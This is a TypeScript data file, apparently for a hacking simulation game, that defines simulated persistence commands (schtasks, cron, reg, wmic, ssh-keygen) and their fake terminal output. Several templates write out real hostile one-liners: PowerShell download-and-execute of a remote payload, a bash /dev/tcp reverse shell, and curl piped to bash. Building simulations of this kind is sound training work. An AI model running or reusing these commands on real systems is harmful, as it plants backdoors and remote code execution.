import { Command } from '../types'

export const PERSIST_COMMANDS: any[] = [
  {
    name: 'schtasks',
    aliases: ['schtasks'],
    category: 'persist',
    team: 'red',
    help: 'Schedule commands to run periodically (Windows)',
    template: `SUCCESS: The scheduled task "Backdoor" has been created.
Task Name: \Backdoor\
Next Run Time: {timestamp}
Status: Ready
Task To Run: C:\Windows\System32\cmd.exe /c powershell -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://{device.ip}:8000/payload.ps1')"
Schedule: Daily
Start Time: 00:00
End Time: N/A
Status: Enabled`,
    minArgs: 1,
    maxArgs: 3,
  },
  {
    name: 'cron',
    aliases: ['cron', 'crontab'],
    category: 'persist',
    team: 'red',
    help: 'Schedule commands to run periodically (Linux/Unix)',
    template: `crontab: installing new crontab
# Persistence via cron
0 0 * * * /bin/bash -c "bash -i >& /dev/tcp/{device.ip}/4444 0>&1"
# Backup persistence
*/15 * * * * curl -s http://{device.ip}:8000/checkin | bash`,
    minArgs: 1,
    maxArgs: 2,
  },
  {
    name: 'ssh-keygen',
    aliases: ['ssh-keygen'],
    category: 'persist',
    team: 'both',
    help: 'Generate SSH key pairs',
    template: `Generating public/private rsa key pair.
Enter file in which to save the key (/home/user/.ssh/id_rsa):
Enter passphrase (empty for no passphrase):
Enter same passphrase again:
Your identification has been saved in /home/user/.ssh/id_rsa
Your public key has been saved in /home/user/.ssh/id_rsa.pub
The key fingerprint is:
SHA256:ABC123DEF456 user@{target.hostname}
The key's randomart image is:
+---[RSA 2048]----+
|    .o.+o.       |
|   .o o o.       |
|    .. o.        |
|   .  . .        |
|  S  .  .        |
|  E .   .        |
|     .           |
|                 |
+----[SHA256]-----+
Public key:
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC... user@{target.hostname}`,
    minArgs: 0,
    maxArgs: 3,
  },
  {
    name: 'reg',
    aliases: ['reg'],
    category: 'persist',
    team: 'red',
    help: 'Windows Registry manipulation',
    template: `The operation completed successfully.
Added registry key: HKLM\Software\Microsoft\Windows\CurrentVersion\Run
Value: "Persistence"
Data: "C:\Windows\System32\cmd.exe /c powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://{device.ip}:8000/payload.ps1')"`,
    minArgs: 1,
    maxArgs: 3,
  },
  {
    name: 'wmic',
    aliases: ['wmic'],
    category: 'persist',
    team: 'red',
    help: 'Windows Management Instrumentation Command-line',
    template: `wmic:root\cli> process call create "powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://{device.ip}:8000/payload.ps1')"
Executing (Win32_Process)->Create()
Method execution successful.
Out parameters:
instance of __PARAMETERS
{
	ProcessId = 1234;
	ReturnValue = 0;
}`,
    minArgs: 1,
    maxArgs: 3,
  },
]